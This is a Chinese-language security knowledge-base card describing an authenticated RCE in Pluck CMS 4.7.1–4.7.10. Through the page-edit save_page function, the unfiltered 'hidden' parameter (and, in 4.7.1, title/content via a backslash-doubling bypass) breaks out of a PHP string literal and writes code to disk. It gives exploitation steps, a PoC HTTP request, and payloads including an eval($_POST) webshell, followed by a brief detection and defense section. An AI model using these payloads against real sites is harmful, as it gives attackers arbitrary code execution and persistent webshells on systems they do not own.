---
id: web-php-rce-pluck-save-page-hidden-quote-escape
title: Pluck CMS 页面编辑 save_page 拼接写 PHP：hidden 参数未过滤单引号闭合 $data 写 shell，4.7.1 另可用反斜杠+单引号绕过 sanitize
type: scenario
domain: web
path: web/php/rce
technique: pluck-save-page-hidden-quote-escape-php-write
tags:
- pluck
- cms
- php
- rce
- backend
- quote-escape
- file-write
- save-page
- hidden-param
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: 4.7.1 - 4.7.10（原文明确）
verification:
  verified_by: V1258
  verified_at: '2026-12-14T16:16:48+08:00'
  notes: 已对照原文与 14 张图片核对：admin.php action=editpage include editpage.php、save_page 拼接  后 save_file(PAGE_DIR/....php)、save_file 字符串分支 fputs、sanitize 为反斜杠加倍+htmlspecialchars（不处理单引号）、hidden 裸拼接单引号闭合写 shell（4.7.1/4.7.10 均实测）、4.7.1 title/content 反斜杠+单引号绕过、4.7.10 functions.admin.php 530-550 hidden 与 module_additional_data 键值未过滤、写入 data/settings/pages/<id>.<seoname>.php 后 include 执行，均与原文及截图一致。affected_versions 保持作者按原文标注的 4.7.1 - 4.7.10（4.7.1 已存在、4.7.10 仍受影响）。dedup 与同 CMS blog_save_post 卡为 append_scenario，入口/参数/目录不同并列保留。
url: /docs/web/php/rce/web-php-rce-pluck-save-page-hidden-quote-escape/
draft: false
kb_aliases:
- Pluck save_page RCE
- Pluck hidden 参数注入
- editpage 写 shell
- Pluck 4.7.10 代码执行
- 反斜杠单引号绕过 sanitize
- save_file PAGE_DIR php
---

## 一句话结论

Pluck CMS 4.7.1–4.7.10 后台页面编辑功能中，`save_page()` 把 `title`/`content`/`hidden` 等 POST 参数拼进 `<?php ... ?>` 代码后交给 `save_file()` 写成 `data/settings/pages/<id>.<seoname>.php`；`title`/`content` 经过 sanitize，但 `hidden` 参数完全未过滤，用 `';phpinfo();/*` 即可闭合 `$hidden = '...'` 字符串写入任意 PHP 代码，页面被加载时自动 include 执行；4.7.1 中 `title`/`content` 还可利用 sanitize 的反斜杠加倍（`1\';phpinfo();/*`）让单引号脱离转义而闭合字符串，4.7.10 该写法失效但 `hidden` 依旧可写。

## 原理

- **入口与调用**：后台 `admin.php?action=editpage` 分支 `include_once('data/inc/editpage.php')`；编辑页把 `$_POST['title']`、`$_POST['content']`、`$_POST['hidden']`、`sub_page`、`description`、`keywords` 等直接传给 `save_page(...)`。
- **代码拼接**：`save_page()` 中构造 `$data = '<?php'."\n".'$title = \''.sanitize($title).'\';'."\n".'$content = \''.sanitize($content, false).'\';'."\n".'$hidden = \''.$hidden.'\';'`，随后 `save_file(PAGE_DIR.'/'.$newfile.'.php', $data)` 落盘为可执行 PHP 页面文件。
- **save_file 的写文件语义**：内容为数组时按 `<?php $var = 'value'; ?>` 模板生成；内容为字符串时直接 `fputs` 原样写入。本场景 `$data` 是字符串，因此拼接出的 PHP 源码原样落盘。
- **hidden 未过滤**：`$hidden` 直接拼进单引号字面量，没有任何 sanitize；提交 `';phpinfo();/*` 后生成 `$hidden = '';phpinfo();/*';`，字符串立即闭合，`phpinfo()` 作为 PHP 代码执行，`/*` 注释掉尾部残留。
- **4.7.1 的 title/content 绕过**：截图中的 sanitize 实际做的是 `str_replace('\\','\\\\',$var)`（把反斜杠替换为双反斜杠）并在 `$html=true` 时 `htmlspecialchars`，并不处理单引号；输入 `1\';phpinfo();/*` 被加倍为 `1\\';phpinfo();/*`，生成 `$title = '1\\';phpinfo();/*';`，PHP 把 `'1\\'` 解析为含反斜杠的字符串后由单引号结束语句，`phpinfo();` 执行。原文表述为“sanitize 过滤单引号”，按截图代码实际是反斜杠加倍导致引号脱离转义。
- **4.7.10 的变化**：`save_page()` 改为 `$title`/`$seoname` 经 sanitize、`$content` 经 sanitizePageContent，但 `$hidden` 仍是 `'.$hidden.'` 裸拼接；实测 `\';` 写法在 title/content 中不再生效（`\'` 保持转义），而 hidden 的 `';` 仍可闭合写 shell。源码截图同时显示 `module_additional_data` 的键和值也直接拼进 `$data`（`foreach ($module_additional_data as $var => $value) { $data .= "\n".'$'.$var.' = \''.$value.'\';'; }`），是同类未过滤拼接点。
- **为什么自动执行**：写入的文件位于 `data/settings/pages/` 等 Web 目录，CMS 在编辑/访问对应页面时 include 该文件，因此保存后访问页面（或编辑页刷新）即触发代码执行，无需知道文件名。
- **前提**：页面编辑属于后台功能，需要管理员口令/会话；该漏洞是“后台 → 代码执行”的权限提升面，可配合弱口令、口令泄露或后台 CSRF 使用。

## 触发条件

- Pluck CMS 4.7.1–4.7.10（原文明确该问题自 4.7.1 存在，4.7.10 仍可利用）。
- 攻击者拥有后台管理权限（弱口令、口令泄露、会话劫持或 CSRF）。
- `data/settings/pages/` 等页面目录可写且其中的 `.php` 文件会被 CMS include/访问。
- hidden 参数未过滤（4.7.1 与 4.7.10 均如此）；4.7.1 还可利用 title/content 的反斜杠+单引号组合。

## 利用步骤

1. 登录 Pluck 后台，进入页面编辑：`admin.php?action=editpage&page=<id>`（或新建页面）。
2. 在 `hidden` 字段填入 `';phpinfo();/*`（或 `';eval($_POST[1]);//` 一类一句话），其余字段填正常值，提交保存。
3. 生成 `data/settings/pages/<id>.<seoname>.php`，其中 `$hidden = '';phpinfo();/*';`；刷新编辑页或访问该页面，CMS include 文件触发执行。
4. 4.7.1 可将 `title` 或 `content` 设为 `1\';phpinfo();/*` 触发同类闭合（sanitize 反斜杠加倍使引号生效）。
5. 写入功能完整的 webshell（如 `';eval($_POST[1]);//`）后，通过 POST 参数执行任意 PHP 代码/系统命令。

## PoC

```text
# 4.7.1 - 4.7.10 通用（hidden 未过滤）
POST /admin.php?action=editpage&page=1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

title=1&content=1&hidden=';phpinfo();/*

生成文件 data/settings/pages/1.<seoname>.php：
<?php
$title = '1';
$content = '1';
$hidden = '';phpinfo();/*';
?>
```

```text
# 4.7.1 title/content 绕过 sanitize（反斜杠被加倍，单引号闭合字符串）
title=1\';phpinfo();/*&content=1&hidden=no

生成：$title = '1\\';phpinfo();/*';
```

## 变体与关联

- 关联：[[web-php-rce-pluck-blog-save-post-category-quote-escape]]（同 CMS、同 `save_file` 写 PHP 的 sink，但入口是 `blog_save_post` 的分类字段，本卡是页面编辑 `save_page` 的 hidden 字段，函数与参数不同）；[[web-generic-file-upload-pluck-installmodule-zip-webshell]]、[[web-generic-file-upload-pluck-cve-2022-26965-theme-zip-info-php-rce]]（同 CMS 的其他上传/主题入口）。
- 变体：`module_additional_data` 的键值在 4.7.10 同样未过滤，可作为 hidden 之外的注入点；写入 eval/命令执行 shell 而非 phpinfo。
- 边界：需要后台权限；页面目录禁止 PHP 解析、字段统一 `var_export`/`addslashes` 或改为非可执行格式存储时失效。

## 检测与防御

- 检测：页面保存请求中 `hidden` 字段含单引号、反斜杠或 `<?php`/函数调用特征；`data/settings/pages/*.php` 出现可疑代码或语法错误告警（如 unterminated comment）；后台短时间创建异常页面。
- 防御：所有写入 PHP 文件的字段统一使用 `var_export`/`addslashes` 正确转义或改用 JSON/数据库存储；页面数据目录禁止 PHP 解析；后台口令加固、限制后台来源 IP 并加 CSRF 防护；上线前对 `save_file` 类拼接函数做代码审计。
